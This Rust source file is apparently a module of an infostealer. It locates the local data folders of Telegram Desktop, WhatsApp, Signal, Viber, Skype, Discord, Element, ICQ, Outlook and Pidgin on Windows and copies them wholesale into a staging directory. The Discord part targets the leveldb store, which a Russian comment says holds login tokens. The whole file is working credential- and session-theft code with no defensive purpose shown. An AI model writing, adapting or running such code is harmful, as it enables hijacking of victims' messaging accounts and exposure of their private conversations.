use std::fs;
use std::path::{Path, PathBuf};
use md5::{Md5, Digest};

pub fn collect(base: &PathBuf) -> String {
    let mut out = String::new();
    out.push_str(&telegram(base));
    out.push_str(&whatsapp(base));
    out.push_str(&signal(base));
    out.push_str(&viber(base));
    out.push_str(&skype(base));
    out.push_str(&discord(base));
    out.push_str(&element(base));
    out.push_str(&icq(base));
    out.push_str(&outlook(base));
    out.push_str(&pidgin(base));
    out
}

fn unique_suffix(p: &Path) -> String {
    let mut h = Md5::new();
    h.update(p.to_string_lossy().as_bytes());
    format!("{:x}", h.finalize())[..8].to_string()
}

fn copy_dir_recursive(src: &Path, dst: &Path) -> std::io::Result<()> {
    fs::create_dir_all(dst)?;
    for e in fs::read_dir(src)?.flatten() {
        let p = e.path();
        let name = p.file_name().unwrap();
        let d = dst.join(name);
        if p.is_dir() { copy_dir_recursive(&p, &d)?; }
        else { fs::copy(&p, &d)?; }
    }
    Ok(())
}

fn telegram(base: &PathBuf) -> String {
    let mut out = String::new();
    let roaming = dirs::data_dir().unwrap_or_default();
    let candidates = [
        roaming.join("Telegram Desktop").join("tdata"),
        dirs::data_local_dir().unwrap_or_default().join("Telegram Desktop").join("tdata"),
    ];
    for tdata in candidates {
        if !tdata.exists() { continue; }
        let dest = base.join(format!("tg_tdata_{}", unique_suffix(&tdata)));
        if copy_dir_recursive(&tdata, &dest).is_ok() {
            out.push_str(&format!("\n[messenger] Telegram Desktop -> {}", dest.display()));
            break;
        }
    }
    out
}

fn whatsapp(base: &PathBuf) -> String {
    let mut out = String::new();
    let roaming = dirs::data_dir().unwrap_or_default();
    let p = roaming.join("WhatsApp");
    if p.exists() {
        let dest = base.join(format!("whatsapp_{}", unique_suffix(&p)));
        if copy_dir_recursive(&p, &dest).is_ok() {
            out.push_str(&format!("\n[messenger] WhatsApp -> {}", dest.display()));
        }
    }
    out
}

fn signal(base: &PathBuf) -> String {
    let mut out = String::new();
    let roaming = dirs::data_dir().unwrap_or_default();
    let local = dirs::data_local_dir().unwrap_or_default();
    for p in [roaming.join("Signal"), local.join("Signal")] {
        if p.exists() {
            let dest = base.join(format!("signal_{}", unique_suffix(&p)));
            if copy_dir_recursive(&p, &dest).is_ok() {
                out.push_str(&format!("\n[messenger] Signal -> {}", dest.display()));
                break;
            }
        }
    }
    out
}

fn viber(base: &PathBuf) -> String {
    let mut out = String::new();
    let roaming = dirs::data_dir().unwrap_or_default();
    let p = roaming.join("ViberPC");
    if p.exists() {
        let dest = base.join(format!("viber_{}", unique_suffix(&p)));
        if copy_dir_recursive(&p, &dest).is_ok() {
            out.push_str(&format!("\n[messenger] Viber -> {}", dest.display()));
        }
    }
    out
}

fn skype(base: &PathBuf) -> String {
    let mut out = String::new();
    let roaming = dirs::data_dir().unwrap_or_default();
    let p = roaming.join("Skype");
    if p.exists() {
        let dest = base.join(format!("skype_{}", unique_suffix(&p)));
        if copy_dir_recursive(&p, &dest).is_ok() {
            out.push_str(&format!("\n[messenger] Skype -> {}", dest.display()));
        }
    }
    out
}

fn discord(base: &PathBuf) -> String {
    let mut out = String::new();
    let roaming = dirs::data_dir().unwrap_or_default();
    // Discord токены в leveldb: %APPDATA%\discord\Local Storage\leveldb
    let p = roaming.join("discord").join("Local Storage").join("leveldb");
    if p.exists() {
        let dest = base.join(format!("discord_ldb_{}", unique_suffix(&p)));
        if copy_dir_recursive(&p, &dest).is_ok() {
            out.push_str(&format!("\n[messenger] Discord tokens -> {}", dest.display()));
        }
    }
    // также кэш
    let p2 = roaming.join("discord").join("Cache");
    if p2.exists() {
        let dest = base.join(format!("discord_cache_{}", unique_suffix(&p2)));
        let _ = copy_dir_recursive(&p2, &dest);
    }
    out
}

fn element(base: &PathBuf) -> String {
    let mut out = String::new();
    let roaming = dirs::data_dir().unwrap_or_default();
    for p in [roaming.join("Element"), roaming.join("Riot")] {
        if p.exists() {
            let dest = base.join(format!("element_{}", unique_suffix(&p)));
            if copy_dir_recursive(&p, &dest).is_ok() {
                out.push_str(&format!("\n[messenger] Element -> {}", dest.display()));
                break;
            }
        }
    }
    out
}

fn icq(base: &PathBuf) -> String {
    let mut out = String::new();
    let roaming = dirs::data_dir().unwrap_or_default();
    let p = roaming.join("ICQ");
    if p.exists() {
        let dest = base.join(format!("icq_{}", unique_suffix(&p)));
        if copy_dir_recursive(&p, &dest).is_ok() {
            out.push_str(&format!("\n[messenger] ICQ -> {}", dest.display()));
        }
    }
    out
}

fn outlook(base: &PathBuf) -> String {
    let mut out = String::new();
    let local = dirs::data_local_dir().unwrap_or_default();
    let p = local.join("Microsoft").join("Outlook");
    if p.exists() {
        let dest = base.join(format!("outlook_{}", unique_suffix(&p)));
        if copy_dir_recursive(&p, &dest).is_ok() {
            out.push_str(&format!("\n[messenger] Outlook -> {}", dest.display()));
        }
    }
    out
}

fn pidgin(base: &PathBuf) -> String {
    let mut out = String::new();
    let roaming = dirs::data_dir().unwrap_or_default();
    let p = roaming.join(".purple");
    if p.exists() {
        let dest = base.join(format!("pidgin_{}", unique_suffix(&p)));
        if copy_dir_recursive(&p, &dest).is_ok() {
            out.push_str(&format!("\n[messenger] Pidgin -> {}", dest.display()));
        }
    }
    out
}
